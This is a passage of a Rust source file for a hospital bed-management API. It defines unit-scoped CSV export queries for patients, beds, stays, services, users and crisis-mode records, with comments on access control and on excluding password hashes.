//! CSV export and import.
//!
//! Export is the one place where the read side has to be careful in a way
//! the screens are not. A screen shows a ward what that ward may see, one
//! screen at a time; a CSV is the same data taken out of the building,
//! sorted and forwarded. So every dataset passes through [`visible_units`]
//! before a row is rendered, and the one that should not leave the admin's
//! hands at all — user accounts — says so.
//!
//! Import is deliberately narrower. It covers the reference lists an admin
//! builds once by hand and would rather type into a spreadsheet than click
//! through forty times, plus patients for the morning a hospital migrates.
//! It does not cover operational rows: a CSV that can lay a verrou on a
//! bed, book a provider outside their hours, or order four hundred trays
//! is a CSV that can stop a ward, and those stay behind the screens that
//! show what a row will do before it lands.
//!
//! Every import is a **dry run unless told otherwise**. The point is not
//! that writing is dangerous but that a bad row discovered on line 400 of
//! a 500-line file is discovered too late to fix cheaply. The report names
//! every rejected line and why; the same call with `?dry_run=false` writes
//! what survived.

use axum::{
    extract::{Path, Query, State},
    http::{header, HeaderValue},
    routing::get,
    Router,
};
use chrono::{Datelike, Timelike, Utc};
use sqlx::{PgPool, Row as _};
use uuid::Uuid;

use crate::api::board::visible_units;
use crate::auth::AuthUser;
use crate::error::{ApiError, ApiResult};
use crate::AppState;
use pm_core::rules::Role;

pub fn routes() -> Router<AppState> {
    Router::new()
        .route("/export", get(registry))
        .route("/export/{dataset}", get(export))
}

/// Datasets available for export, with the query that produces them.
///
/// Every column in every query here is text: `COALESCE(x, '')` for nullable
/// strings, `::text` for numbers, `to_char(...)` for timestamps. That is a
/// deliberate constraint, not a limitation. Reading typed rows into Rust
/// tuples meant one destructuring per dataset, and the tuples are not
/// iterators, and a nullable column read as `String` is a compile error
/// three files away from where it should have been caught. Text in, text
/// out means a dataset is a SQL string and nothing else, and [`collect`]
/// can be written once for all of them.
struct Dataset {
    headers: &'static [&'static str],
    sql: &'static str,
    /// Whether the query takes `$1` as a unit-scope array.
    scoped: bool,
    /// Admin only. A user list is the file that gets emailed to whoever is
    /// doing the audit.
    admin: bool,
}

fn dataset(name: &str) -> ApiResult<Dataset> {
    Ok(match name {
        "patients" => Dataset {
            headers: &[
                "reference", "first_name", "last_name", "sex", "birth_date", "mobility",
                "specialty", "phone", "notes", "active",
            ],
            // The identity table has no unit column, so the link runs through
            // stays: a patient belongs in your file if they have ever had a
            // stay in a unit you can see. That is the narrowest honest rule
            // available — narrower would drop patients you are actively
            // caring for, wider would hand over the whole registry.
            //
            // A patient with no stays at all is not in a unit-scoped caller's
            // export. They are not in any unit, so there is no unit that
            // grants them. Admins (`$1 IS NULL`) still see everyone.
            //
            // Every stay status counts, cancelled ones included: the question
            // is whether this patient was ever on your ward's books, not
            // whether the episode completed.
            sql: "SELECT p.external_ref, p.first_name, p.last_name, p.sex, \
                        COALESCE(p.birth_date::text, ''), p.mobility_level, \
                        COALESCE(s.code, ''), COALESCE(p.phone, ''), COALESCE(p.notes, ''), \
                        CASE WHEN p.is_active THEN 'yes' ELSE 'no' END \
                   FROM patients p \
                   LEFT JOIN specialties s ON s.id = p.specialty_id \
                  WHERE ($1::uuid[] IS NULL OR EXISTS ( \
                            SELECT 1 FROM stays ps \
                             WHERE ps.patient_id = p.id \
                               AND ps.unit_id = ANY($1))) \
                  ORDER BY p.last_name, p.first_name",
            scoped: true,
            admin: false,
        },
        "beds" => Dataset {
            headers: &[
                "unit_code", "unit", "room", "room_type", "capacity", "bed", "grade",
                "active", "occupant",
            ],
            sql: "SELECT u.code, u.name, r.label, COALESCE(t.code, ''), r.capacity::text, \
                        b.label, \
                        (b.grade_adjust + b.grade_override + COALESCE(t.grade_delta, 0::smallint))::text, \
                        CASE WHEN b.is_active THEN 'yes' ELSE 'no' END, \
                        COALESCE(pt.first_name || ' ' || pt.last_name, '') \
                   FROM beds b \
                   JOIN rooms r ON r.id = b.room_id \
                   JOIN units u ON u.id = r.unit_id \
                   LEFT JOIN room_types t ON t.code = r.type_code \
                   LEFT JOIN stays s ON s.bed_id = b.id AND s.status = 'active' \
                   LEFT JOIN patients pt ON pt.id = s.patient_id \
                  WHERE ($1::uuid[] IS NULL OR u.id = ANY($1)) \
                  ORDER BY u.code, r.label, b.label",
            scoped: true,
            admin: false,
        },
        "stays" => Dataset {
            headers: &[
                "reference", "patient", "unit_code", "room", "bed", "status",
                "planned_start", "planned_end", "companion", "actual_start",
            ],
            sql: "SELECT p.external_ref, p.first_name || ' ' || p.last_name, u.code, \
                        COALESCE(r.label, ''), COALESCE(b.label, ''), s.status, \
                        COALESCE(to_char(s.planned_start, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(s.planned_end, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(s.companion_relation, ''), \
                        COALESCE(to_char(s.actual_start, 'YYYY-MM-DD HH24:MI'), '') \
                   FROM stays s \
                   JOIN patients p ON p.id = s.patient_id \
                   JOIN units u ON u.id = s.unit_id \
                   LEFT JOIN rooms r ON r.id = s.room_id \
                   LEFT JOIN beds b ON b.id = s.bed_id \
                  WHERE ($1::uuid[] IS NULL OR s.unit_id = ANY($1)) \
                  ORDER BY s.planned_start DESC",
            scoped: true,
            admin: false,
        },
        "work_orders" => Dataset {
            headers: &[
                "title", "kind", "priority", "status", "asset", "unit_code", "bed",
                "due", "closed", "created",
            ],
            sql: "SELECT w.title, w.kind, w.priority, w.status, \
                        COALESCE(a.label, w.target_label, ''), COALESCE(u.code, ''), \
                        COALESCE(b.label, ''), \
                        COALESCE(to_char(w.due_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(w.closed_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(w.created_at, 'YYYY-MM-DD HH24:MI'), '') \
                   FROM work_orders w \
                   LEFT JOIN assets a ON a.id = w.asset_id \
                   LEFT JOIN units u ON u.id = w.unit_id \
                   LEFT JOIN beds b ON b.id = w.bed_id \
                  WHERE ($1::uuid[] IS NULL OR w.unit_id IS NULL OR w.unit_id = ANY($1)) \
              ORDER BY w.created_at DESC",
            scoped: true,
            admin: false,
        },
        "turnovers" => Dataset {
            headers: &[
                "unit_code", "room", "bed", "kind", "state", "started", "cleaned",
                "released", "note",
            ],
            sql: "SELECT u.code, r.label, COALESCE(b.label, ''), t.kind, t.state, \
                        COALESCE(to_char(t.started_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(t.cleaned_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(t.released_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(t.note, '') \
                   FROM hk_turnovers t \
                   JOIN rooms r ON r.id = t.room_id \
                   JOIN units u ON u.id = r.unit_id \
                   LEFT JOIN beds b ON b.id = t.bed_id \
                  WHERE ($1::uuid[] IS NULL OR u.id = ANY($1)) \
                  ORDER BY t.created_at DESC",
            scoped: true,
            admin: false,
        },
        "meal_orders" => Dataset {
            headers: &[
                "date", "meal", "reference", "patient", "unit_code", "option", "status",
                "companion", "note",
            ],
            sql: "SELECT to_char(o.order_date, 'YYYY-MM-DD'), o.meal, p.external_ref, \
                        p.first_name || ' ' || p.last_name, u.code, \
                        COALESCE(o.option_code, ''), o.status, \
                        CASE WHEN o.companion THEN 'yes' ELSE 'no' END, COALESCE(o.note, '') \
                   FROM meal_orders o \
                   JOIN patients p ON p.id = o.patient_id \
                   JOIN units u ON u.id = o.unit_id \
                  WHERE ($1::uuid[] IS NULL OR o.unit_id = ANY($1)) \
                  ORDER BY o.order_date DESC, u.code",
            scoped: true,
            admin: false,
        },
        "transports" => Dataset {
            headers: &[
                "scheduled", "kind", "reference", "patient", "from_unit", "to_unit",
                "destination", "status", "vehicle", "wheelchair",
            ],
            sql: "SELECT to_char(t.scheduled_at, 'YYYY-MM-DD HH24:MI'), t.kind, \
                        p.external_ref, p.first_name || ' ' || p.last_name, \
                        COALESCE(fu.code, ''), COALESCE(tu.code, ''), \
                        COALESCE(t.destination, ''), t.status, COALESCE(v.label, ''), \
                        CASE WHEN t.needs_wheelchair THEN 'yes' ELSE 'no' END \
                   FROM transport_requests t \
                   JOIN patients p ON p.id = t.patient_id \
                   LEFT JOIN units fu ON fu.id = t.from_unit_id \
                   LEFT JOIN units tu ON tu.id = t.to_unit_id \
                   LEFT JOIN vehicles v ON v.id = t.vehicle_id \
                  WHERE ($1::uuid[] IS NULL OR t.from_unit_id = ANY($1) OR t.to_unit_id = ANY($1)) \
                  ORDER BY t.scheduled_at DESC",
            scoped: true,
            admin: false,
        },
        "bookings" => Dataset {
            headers: &[
                "scheduled", "service", "provider", "reference", "patient", "unit_code",
                "status", "bed", "note",
            ],
            sql: "SELECT to_char(k.scheduled_at, 'YYYY-MM-DD HH24:MI'), i.label, \
                        COALESCE(pr.name, ''), p.external_ref, \
                        p.first_name || ' ' || p.last_name, u.code, k.status, \
                        COALESCE(b.label, ''), COALESCE(k.note, '') \
                   FROM service_bookings k \
                   JOIN service_items i ON i.id = k.item_id \
                   JOIN patients p ON p.id = k.patient_id \
                   JOIN units u ON u.id = k.unit_id \
                   LEFT JOIN service_providers pr ON pr.id = i.provider_id \
                   LEFT JOIN beds b ON b.id = k.bed_id \
                  WHERE ($1::uuid[] IS NULL OR k.unit_id = ANY($1)) \
                  ORDER BY k.scheduled_at DESC",
            scoped: true,
            admin: false,
        },
        "visits" => Dataset {
            headers: &[
                "reference", "patient", "visitor", "relation", "party_size", "badge",
                "scheduled", "arrived", "departed", "status",
            ],
            sql: "SELECT p.external_ref, p.first_name || ' ' || p.last_name, v.visitor_name, \
                        COALESCE(v.visitor_relation, ''), v.party_size::text, \
                        COALESCE(v.badge_code, ''), \
                        COALESCE(to_char(v.scheduled_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(v.arrived_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(v.departed_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        v.status \
                   FROM visits v \
                   JOIN patients p ON p.id = v.patient_id \
                  WHERE ($1::uuid[] IS NULL OR v.unit_id IS NULL OR v.unit_id = ANY($1)) \
                  ORDER BY v.created_at DESC",
            scoped: true,
            admin: false,
        },
        "block_reasons" => Dataset {
            headers: &[
                "code", "label_fr", "color", "sort_order", "blocks_using", "active",
            ],
            sql: "SELECT br.code, COALESCE(tr.label, br.code), br.color, \
                        br.sort_order::text, \
                        (SELECT count(*) FROM bed_blocks bb WHERE bb.reason_code = br.code)::text, \
                        CASE WHEN br.is_active THEN 'yes' ELSE 'no' END \
                   FROM block_reasons br \
                   LEFT JOIN block_reason_translations tr \
                          ON tr.reason_id = br.id AND tr.locale = 'fr' \
                  ORDER BY br.sort_order, br.code",
            scoped: false,
            admin: false,
        },
        "room_types" => Dataset {
            headers: &[
                "code", "label_fr", "min_beds", "max_beds", "grade_delta", "color",
                "sort_order", "rooms_using", "active",
            ],
            sql: "SELECT t.code, COALESCE(tr.label, t.code), t.min_beds::text, \
                        t.max_beds::text, t.grade_delta::text, t.color, t.sort_order::text, \
                        (SELECT count(*) FROM rooms r WHERE r.type_code = t.code)::text, \
                        CASE WHEN t.is_active THEN 'yes' ELSE 'no' END \
                   FROM room_types t \
                   LEFT JOIN room_type_translations tr \
                          ON tr.type_id = t.id AND tr.locale = 'fr' \
                  ORDER BY t.sort_order, t.code",
            scoped: false,
            admin: false,
        },
        "specialties" => Dataset {
            headers: &["code", "name_fr", "color", "sort_order", "active"],
            sql: "SELECT s.code, COALESCE(tr.name, s.code), s.color, s.sort_order::text, \
                        CASE WHEN s.is_active THEN 'yes' ELSE 'no' END \
                   FROM specialties s \
                   LEFT JOIN specialty_translations tr \
                          ON tr.specialty_id = s.id AND tr.locale = 'fr' \
                  ORDER BY s.sort_order, s.code",
            scoped: false,
            admin: false,
        },
        "providers" => Dataset {
            headers: &["name", "kind", "contact", "active", "hours"],
            // `starts`/`ends` are stored as text ("09:00"), not as a Postgres
            // `time`, so there is nothing to format — and asking for
            // `to_char(text, …)` is a 500 rather than a typo.
            sql: "SELECT p.name, p.kind, COALESCE(p.contact, ''), \
                        CASE WHEN p.is_active THEN 'yes' ELSE 'no' END, \
                        COALESCE(( \
                            SELECT string_agg( \
                                d.day::text || ':' || d.starts || '-' || d.ends \
                                    || '/' || d.cap::text, \
                                ' | ' ORDER BY d.day) \
                              FROM ( \
                                SELECT h.day_of_week AS day, h.starts, h.ends, \
                                       h.max_appts AS cap \
                                  FROM provider_hours h WHERE h.provider_id = p.id \
                              ) d \
                        ), '') \
                   FROM service_providers p ORDER BY p.name",
            scoped: false,
            admin: false,
        },
        "service_catalog" => Dataset {
            headers: &["code", "label", "category", "provider", "duration_min", "active"],
            sql: "SELECT i.code, i.label, i.category, COALESCE(pr.name, ''), \
                        i.duration_min::text, \
                        CASE WHEN i.is_active THEN 'yes' ELSE 'no' END \
                   FROM service_items i \
                   LEFT JOIN service_providers pr ON pr.id = i.provider_id \
                  ORDER BY i.category, i.label",
            scoped: false,
            admin: false,
        },
        "menus" => Dataset {
            headers: &["date", "meal", "unit_code", "title", "options_json", "active"],
            sql: "SELECT to_char(m.menu_date, 'YYYY-MM-DD'), m.meal, u.code, m.title, \
                        COALESCE(m.options::text, ''), \
                        CASE WHEN m.is_active THEN 'yes' ELSE 'no' END \
                   FROM meal_menus m JOIN units u ON u.id = m.unit_id \
                  WHERE ($1::uuid[] IS NULL OR m.unit_id = ANY($1)) \
                  ORDER BY m.menu_date, u.code, m.meal",
            scoped: true,
            admin: false,
        },
        "users" => Dataset {
            // No password_hash and no failed_logins. An export is the file
            // that leaves the building, and a hash is a third of the way to
            // an offline crack attempt.
            headers: &[
                "username", "display_name", "role", "locale", "unit_codes", "active",
                "last_login",
            ],
            sql: "SELECT u.username, u.display_name, u.role, u.locale, \
                        COALESCE(( \
                            SELECT string_agg(x.code, '|' ORDER BY x.code) \
                              FROM unnest(u.unit_scope) AS s(id) \
                              JOIN units x ON x.id = s.id), ''), \
                        CASE WHEN u.is_active THEN 'yes' ELSE 'no' END, \
                        COALESCE(to_char(u.last_login_at, 'YYYY-MM-DD HH24:MI'), '') \
                   FROM users u ORDER BY u.username",
            scoped: false,
            admin: true,
        },
        // -------------------------------------------------------------------
        // Operational lists that were missing an export.
        //
        // Every one of these has a screen that renders it. The rule this file
        // states at the top — the export is scoped like the screen, never
        // looser — is what makes adding them safe rather than merely easy.
        // -------------------------------------------------------------------
        "blocks" => Dataset {
            headers: &[
                "unit_code", "room", "bed", "kind", "reason_code", "starts", "ends", "reason",
                "created_by",
            ],
            sql: "SELECT u.code, r.label, b.label, k.kind, \
                        COALESCE(k.reason_code, ''), \
                        to_char(k.starts_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(to_char(k.ends_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(k.reason, ''), COALESCE(usr.display_name, '') \
                   FROM bed_blocks k \
                   JOIN beds b ON b.id = k.bed_id \
                   JOIN rooms r ON r.id = b.room_id \
                   JOIN units u ON u.id = r.unit_id \
                   LEFT JOIN users usr ON usr.id = k.created_by \
                  WHERE ($1::uuid[] IS NULL OR u.id = ANY($1)) \
                  ORDER BY k.starts_at DESC",
            scoped: true,
            admin: false,
        },
        "assets" => Dataset {
            headers: &[
                "kind", "label", "serial", "vendor", "model", "purchased", "status", "unit_code",
                "room", "bed", "building", "rentable", "notes",
            ],
            // A bed-mounted asset resolves its location through the bed, a
            // loose one through its own columns. Resolving through both and
            // coalescing is what keeps one register with one honest location,
            // rather than two places to look.
            //
            // The building resolves through `poles`, not off `units`: the
            // hierarchy is Hôpital → Bâtiment → Pôle → Unité, and `units`
            // carries `pole_id` only.
            sql: "SELECT a.kind, a.label, COALESCE(a.serial, ''), COALESCE(a.vendor, ''), \
                        COALESCE(a.model, ''), COALESCE(a.purchase_date::text, ''), a.status, \
                        COALESCE(u.code, ''), COALESCE(r.label, ''), COALESCE(b.label, ''), \
                        COALESCE(bd.code, ''), \
                        CASE WHEN a.rentable THEN 'yes' ELSE 'no' END, \
                        COALESCE(a.notes, '') \
                   FROM assets a \
                   LEFT JOIN beds b ON b.id = a.bed_id \
                   LEFT JOIN rooms r ON r.id = COALESCE(a.room_id, b.room_id) \
                   LEFT JOIN units u ON u.id = COALESCE(a.unit_id, r.unit_id) \
                   LEFT JOIN poles p ON p.id = u.pole_id \
                   LEFT JOIN buildings bd ON bd.id = COALESCE(a.building_id, p.building_id) \
                  WHERE ($1::uuid[] IS NULL \
                         OR COALESCE(a.unit_id, r.unit_id) = ANY($1) \
                         OR (a.unit_id IS NULL AND a.bed_id IS NULL)) \
                  ORDER BY a.kind, a.label",
            scoped: true,
            admin: false,
        },
        "rentals" => Dataset {
            headers: &[
                "asset", "reference", "patient", "unit_code", "room", "state", "lent", "due",
                "returned", "note",
            ],
            sql: "SELECT a.label, p.external_ref, p.first_name || ' ' || p.last_name, \
                        COALESCE(u.code, ''), COALESCE(r.label, ''), l.state, \
                        to_char(l.lent_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(to_char(l.due_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(l.returned_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(l.note, '') \
                   FROM rental_loans l \
                   JOIN assets a ON a.id = l.asset_id \
                   JOIN patients p ON p.id = l.patient_id \
                   LEFT JOIN units u ON u.id = l.unit_id \
                   LEFT JOIN rooms r ON r.id = l.room_id \
                  WHERE ($1::uuid[] IS NULL OR l.unit_id IS NULL OR l.unit_id = ANY($1)) \
                  ORDER BY l.lent_at DESC",
            scoped: true,
            admin: false,
        },
        "maintenance_plans" => Dataset {
            headers: &[
                "title", "asset_kind", "specific_asset", "interval_days", "last_done", "next_due",
                "assign_role", "active",
            ],
            sql: "SELECT mp.title, mp.asset_kind, COALESCE(a.label, ''), \
                        mp.interval_days::text, \
                        COALESCE(to_char(mp.last_done_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        to_char(mp.next_due_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(mp.assign_role, ''), \
                        CASE WHEN mp.is_active THEN 'yes' ELSE 'no' END \
                   FROM maintenance_plans mp \
                   LEFT JOIN assets a ON a.id = mp.asset_id \
                  ORDER BY mp.next_due_at",
            scoped: false,
            admin: false,
        },
        "vehicles" => Dataset {
            headers: &["label", "kind", "seats", "active"],
            sql: "SELECT v.label, v.kind, v.seats::text, \
                        CASE WHEN v.is_active THEN 'yes' ELSE 'no' END \
                   FROM vehicles v ORDER BY v.label",
            scoped: false,
            admin: false,
        },
        "visit_hours" => Dataset {
            headers: &["unit_code", "unit", "day_of_week", "starts", "ends", "max_visitors"],
            sql: "SELECT u.code, u.name, h.day_of_week::text, h.starts, h.ends, \
                        h.max_visitors::text \
                   FROM visiting_hours h JOIN units u ON u.id = h.unit_id \
                  WHERE ($1::uuid[] IS NULL OR h.unit_id = ANY($1)) \
                  ORDER BY u.code, h.day_of_week",
            scoped: true,
            admin: false,
        },
        // -------------------------------------------------------------------
        // The registries that had a screen but no way out of it.
        // -------------------------------------------------------------------
        "unit_profiles" => Dataset {
            headers: &[
                "code", "label_fr", "attrs", "sort_order", "units_using", "active",
            ],
            // Only the attributes actually switched on are listed. An export
            // that spelled out `"quiet": false` for every attribute would read
            // as an assertion that the profile has opinions it does not have.
            sql: "SELECT p.code, COALESCE(tr.label, p.code), \
                        COALESCE(( \
                            SELECT string_agg(x.key, ',' ORDER BY x.key) \
                              FROM jsonb_each_text(p.attrs) AS x(key, value) \
                             WHERE x.value = 'true'), ''), \
                        p.sort_order::text, \
                        (SELECT count(*) FROM units uu WHERE uu.profile_code = p.code)::text, \
                        CASE WHEN p.is_active THEN 'yes' ELSE 'no' END \
                   FROM unit_profiles p \
                   LEFT JOIN unit_profile_translations tr \
                         ON tr.profile_id = p.id AND tr.locale = 'fr' \
                  ORDER BY p.sort_order, p.code",
            scoped: false,
            admin: false,
        },
        "placement_policy" => Dataset {
            headers: &["scope", "unit_code", "unit", "knob", "effective", "source"],
            // Not a SQL dataset. The bottom layer of the policy is
            // `defaults()`, a Rust function, and rebuilding it in SQL would
            // put the same rule in two places. The rows come from
            // `settings::export_rows`, which walks the same resolver the
            // screen uses.
            sql: "",
            scoped: false,
            admin: false,
        },
        "compat_matrix" => Dataset {
            headers: &[
                "unit_code", "unit", "existing_tag", "incoming_tag", "verdict", "reason",
                "updated_by", "updated",
            ],
            sql: "SELECT u.code, u.name, uc.existing_tag, uc.incoming_tag, uc.verdict, \
                        uc.reason, COALESCE(usr.display_name, ''), \
                        to_char(uc.updated_at, 'YYYY-MM-DD HH24:MI') \
                   FROM unit_compatibility uc \
                   JOIN units u ON u.id = uc.unit_id \
                   LEFT JOIN users usr ON usr.id = uc.updated_by \
                  ORDER BY u.code, uc.existing_tag, uc.incoming_tag",
            scoped: false,
            admin: false,
        },
        "audit_log" => Dataset {
            headers: &["when", "actor", "action", "entity_type", "entity_id", "detail"],
            sql: "SELECT to_char(a.created_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(a.actor_name, ''), a.action, a.entity_type, \
                        COALESCE(a.entity_id::text, ''), COALESCE(a.detail::text, '') \
                   FROM audit_log a ORDER BY a.created_at DESC",
            scoped: false,
            admin: true,
        },
        // -------------------------------------------------------------------
        // Plan blanc.
        //
        // Not unit-scoped, and deliberately so. The screens show the whole
        // hospital's surge to anyone granted the module, because a crisis does
        // not respect a ward boundary; an export narrowed to the caller's unit
        // scope would show less than the screen does, which is the one
        // inconsistency this file treats as a bug. The boundary on these is
        // the module grant, enforced by `module_of` below.
        // -------------------------------------------------------------------
        "pb_activations" => Dataset {
            headers: &[
                "status", "trigger_reason", "triggered_by", "triggered_at", "lifted_by",
                "lifted_at", "lift_reason", "beds_opened", "recalls",
            ],
            sql: "SELECT a.status, a.trigger_reason, COALESCE(tu.display_name, ''), \
                        to_char(a.triggered_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(lu.display_name, ''), \
                        COALESCE(to_char(a.lifted_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(a.lift_reason, ''), \
                        (SELECT count(*) FROM pb_opened_beds ob \
                          WHERE ob.activation_id = a.id)::text, \
                        (SELECT count(*) FROM pb_recalls r \
                          WHERE r.activation_id = a.id)::text \
                   FROM pb_activations a \
                   LEFT JOIN users tu ON tu.id = a.triggered_by \
                   LEFT JOIN users lu ON lu.id = a.lifted_by \
                  ORDER BY a.triggered_at DESC",
            scoped: false,
            admin: false,
        },
        "pb_beds" => Dataset {
            headers: &[
                "activation", "bed", "source", "unit_code", "room", "row_exists", "row_active",
                "opened", "closed", "closed_as", "note",
            ],
            // `row_exists` is reported because a removed surge bed has no row
            // to join to, and a blank cell would read as missing data rather
            // than as the bed having been deleted on the lift.
            sql: "SELECT a.status, ob.bed_label, ob.source, COALESCE(u.code, ''), \
                        COALESCE(r.label, ''), \
                        CASE WHEN ob.bed_id IS NULL THEN 'no' ELSE 'yes' END, \
                        CASE WHEN b.id IS NULL THEN '' \
                             WHEN b.is_active THEN 'yes' ELSE 'no' END, \
                        to_char(ob.opened_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(to_char(ob.closed_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(ob.closed_as, ''), COALESCE(ob.note, '') \
                   FROM pb_opened_beds ob \
                   JOIN pb_activations a ON a.id = ob.activation_id \
                   LEFT JOIN beds b ON b.id = ob.bed_id \
                   LEFT JOIN rooms r ON r.id = b.room_id \
                   LEFT JOIN units u ON u.id = r.unit_id \
                  ORDER BY a.triggered_at DESC, ob.opened_at",
            scoped: false,
            admin: false,
        },
        "pb_expansions" => Dataset {
            headers: &[
                "activation", "unit_code", "room", "previous_capacity", "raised_to", "restored_at",
                "restored_capacity",
            ],
            sql: "SELECT a.status, u.code, r.label, e.previous_capacity::text, \
                        e.raised_to::text, \
                        COALESCE(to_char(e.restored_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(e.restored_capacity::text, '') \
                   FROM pb_room_expansions e \
                   JOIN pb_activations a ON a.id = e.activation_id \
                   JOIN rooms r ON r.id = e.room_id \
                   JOIN units u ON u.id = r.unit_id \
                  ORDER BY a.triggered_at DESC, u.code, r.label",
            scoped: false,
            admin: false,
        },
        "pb_targets" => Dataset {
            headers: &[
                "activation", "unit_code", "unit", "free_beds", "take_beds", "declared_by",
                "declared_at", "note",
            ],
            sql: "SELECT a.status, u.code, u.name, t.free_beds::text, t.take_beds::text, \
                        COALESCE(d.display_name, ''), \
                        to_char(t.declared_at, 'YYYY-MM-DD HH24:MI'), COALESCE(t.note, '') \
                   FROM pb_unit_targets t \
                   JOIN pb_activations a ON a.id = t.activation_id \
                   JOIN units u ON u.id = t.unit_id \
                   LEFT JOIN users d ON d.id = t.declared_by \
                  ORDER BY a.triggered_at DESC, u.code",
            scoped: false,
            admin: false,
        },
        "pb_recalls" => Dataset {
            headers: &[
                "activation", "name", "role", "contact", "status", "expected_at",
                "acknowledged_at", "called_by", "note",
            ],
            sql: "SELECT a.status, r.full_name, r.role_label, COALESCE(r.contact, ''), \
                        r.status, \
                        COALESCE(to_char(r.expected_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(to_char(r.acknowledged_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(c.display_name, ''), COALESCE(r.note, '') \
                   FROM pb_recalls r \
                   JOIN pb_activations a ON a.id = r.activation_id \
                   LEFT JOIN users c ON c.id = r.called_by \
                  ORDER BY a.triggered_at DESC, r.status, r.full_name",
            scoped: false,
            admin: false,
        },
        "pb_delegations" => Dataset {
            headers: &[
                "activation", "from", "to", "scope", "since", "until", "note",
            ],
            sql: "SELECT a.status, COALESCE(f.display_name, ''), d.to_name, d.scope, \
                        to_char(d.since, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(to_char(d.until_at, 'YYYY-MM-DD HH24:MI'), ''), \
                        COALESCE(d.note, '') \
                   FROM pb_delegations d \
                   JOIN pb_activations a ON a.id = d.activation_id \
                   LEFT JOIN users f ON f.id = d.from_user \
                  ORDER BY a.triggered_at DESC, d.since",
            scoped: false,
            admin: false,
        },
        "pb_journal" => Dataset {
            headers: &["activation", "at", "written_by", "text"],
            sql: "SELECT a.status, to_char(j.entry_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(w.display_name, ''), j.text \
                   FROM pb_journal j \
                   JOIN pb_activations a ON a.id = j.activation_id \
                   LEFT JOIN users w ON w.id = j.written_by \
                  ORDER BY a.triggered_at DESC, j.entry_at",
            scoped: false,
            admin: false,
        },
        "pb_triage" => Dataset {
            headers: &[
                "activation", "patient", "pb_code", "crisis_unit", "severity", "status",
                "admission_kind", "target_unit", "approval_state", "recorded_by", "recorded_at",
            ],
            sql: "SELECT a.status, p.first_name || ' ' || p.last_name, COALESCE(p.pb_code, ''), \
                        cu.code, t.severity, t.status, COALESCE(t.admission_kind, ''), \
                        COALESCE(t.target_unit_label, ''), t.approval_state, \
                        COALESCE(rb.display_name, ''), to_char(t.recorded_at, 'YYYY-MM-DD HH24:MI') \
                   FROM pb_triage_records t \
                   JOIN pb_activations a ON a.id = t.activation_id \
                   JOIN patients p ON p.id = t.patient_id \
                   JOIN units cu ON cu.id = t.crisis_unit_id \
                   LEFT JOIN users rb ON rb.id = t.recorded_by \
                  ORDER BY a.triggered_at DESC, t.recorded_at",
            scoped: false,
            admin: false,
        },
        "pb_supervision" => Dataset {
            headers: &[
                "activation", "patient", "kind", "unit", "reason", "status",
                "requested_by", "requested_at", "decided_by", "decided_at",
            ],
            sql: "SELECT a.status, p.first_name || ' ' || p.last_name, r.kind, \
                        COALESCE(u.name, ''), r.reason, r.status, \
                        COALESCE(rq.display_name, ''), to_char(r.requested_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(dc.display_name, ''), \
                        COALESCE(to_char(r.decided_at, 'YYYY-MM-DD HH24:MI'), '') \
                   FROM pb_supervision_requests r \
                   JOIN pb_activations a ON a.id = r.activation_id \
                   JOIN patients p ON p.id = r.patient_id \
                   LEFT JOIN units u ON u.id = r.unit_id \
                   LEFT JOIN users rq ON rq.id = r.requested_by \
                   LEFT JOIN users dc ON dc.id = r.decided_by \
                  ORDER BY a.triggered_at DESC, r.status = 'pending' DESC, r.requested_at",
            scoped: false,
            admin: false,
        },
        "pb_corrections" => Dataset {
            headers: &[
                "activation", "pb_code", "proposed_first", "proposed_last", "proposed_sex",
                "proposed_birth", "status", "requested_by", "requested_at",
                "approved_by", "approved_at",
            ],
            sql: "SELECT a.status, COALESCE(p.pb_code, ''), c.proposed_first_name, \
                        c.proposed_last_name, COALESCE(c.proposed_sex, ''), \
                        COALESCE(c.proposed_birth_date::text, ''), c.status, \
                        COALESCE(rq.display_name, ''), to_char(c.requested_at, 'YYYY-MM-DD HH24:MI'), \
                        COALESCE(ap.display_name, ''), \
                        COALESCE(to_char(c.approved_at, 'YYYY-MM-DD HH24:MI'), '') \
                   FROM pb_identity_corrections c \
                   JOIN pb_activations a ON a.id = c.activation_id \
                   JOIN patients p ON p.id = c.patient_id \
                   LEFT JOIN users rq ON rq.id = c.requested_by \
                   LEFT JOIN users ap ON ap.id = c.approved_by \
                  ORDER BY a.triggered_at DESC, c.status = 'pending' DESC, c.requested_at",
            scoped: false,
            admin: false,
        },
        other => {
            return Err(ApiError::BadRequest(format!(
                "unknown export `{other}` — call GET /api/export for the list of datasets \
                 available to you"
            )))
        }
    })
}

/// Which picker group a dataset belongs to.
///
/// Kept beside the registry rather than as a field on `Dataset` because it is a
/// presentation concern: nothing in the query path reads it, and a field would
/// have to be right in thirty-three places where a list of names is right in
/// one.
fn group_of(name: &str) -> &'static str {
    match name {
        "specialties" | "block_reasons" | "room_types" | "unit_profiles" | "providers"
